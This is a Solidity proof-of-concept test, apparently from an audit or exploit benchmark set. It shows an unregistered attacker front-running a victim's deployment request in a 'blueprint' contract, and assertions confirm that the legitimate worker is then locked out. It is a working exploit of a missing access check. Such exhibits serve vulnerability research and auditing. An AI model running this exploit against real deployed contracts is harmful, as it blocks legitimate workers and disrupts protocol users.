// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address worker = address(0xCAFE);
        address attacker = address(0xBAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Legitimate worker registers a public key.
        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");

        vm.startPrank(victim);
        bytes32 reqA = blueprint.createProjectIDAndDeploymentRequest(projectA, "proposalA", "server");
        bytes32 reqB = blueprint.createProjectIDAndDeploymentRequest(projectB, "proposalB", "server");
        vm.stopPrank();

        // Before attack: legitimate worker can pick up a fresh request.
        vm.prank(worker);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectB, reqB)
        );
        assertTrue(okBefore, "legitimate pickup before attack failed");

        // Attack: unregistered attacker front-runs and picks up request A.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectA, reqA);

        // After attack: legitimate worker cannot pick up the same fresh request.
        vm.prank(worker);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectA, reqA)
        );
        assertFalse(okAfter, "legitimate pickup after attack succeeded");
    }
}
